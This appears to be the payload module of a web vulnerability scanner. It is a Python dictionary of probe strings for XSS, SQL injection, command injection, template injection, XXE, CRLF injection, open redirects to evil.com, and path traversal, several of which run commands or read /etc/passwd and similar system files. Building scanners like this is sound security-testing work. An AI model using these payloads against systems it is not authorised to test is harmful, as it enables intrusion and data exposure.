# payloads.py

# Payloads for various vulnerabilities used across the scanner
payloads_by_type = {
    "xss": [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "\"><svg/onload=alert(1)>",
        "'\"><script>confirm(document.domain)</script>",
        "<body onload=alert('xss')>",
    ],
    "sqli": [
        "' OR '1'='1",
        "' OR 1=1--",
        "' UNION SELECT NULL,NULL,NULL--",
        "\" OR \"1\"=\"1",
        "' AND sleep(5)--",
    ],
    "cmdi": [
        "test; id",
        "test && whoami",
        "test || uname -a",
        "`whoami`",
        "$(id)",
    ],
    "ssti": [
        "{{7*7}}",
        "{{1337*1}}",
        "${7*7}",
        "<%= 7 * 7 %>",
        "{{ self.__init__.__globals__.os.popen('id').read() }}",
    ],
    "xxe": [
        """<?xml version="1.0" encoding="ISO-8859-1"?>
        <!DOCTYPE foo [ <!ELEMENT foo ANY >
        <!ENTITY xxe SYSTEM "file:///etc/passwd" >]>
        <foo>&xxe;</foo>""",
        """<!DOCTYPE replace [<!ENTITY xxe SYSTEM "file:///windows/win.ini"> ]>
        <data>&xxe;</data>""",
    ],
    "crlf": [
        "%0d%0aInjected-Header:%20crlf",
        "\r\nInjected-Header: crlf",
    ],
    "redirect": [
        "https://evil.com",
        "//evil.com",
        "/\\evil.com",
        "///evil.com",
    ],
    "traversal": [
        "../../../../etc/passwd",
        "..\\..\\..\\..\\boot.ini",
        "%2e%2e/%2e%2e/%2e%2e/etc/passwd",
        "..%c0%af../windows/win.ini",
    ],
}

def load_payloads():
    return payloads_by_type
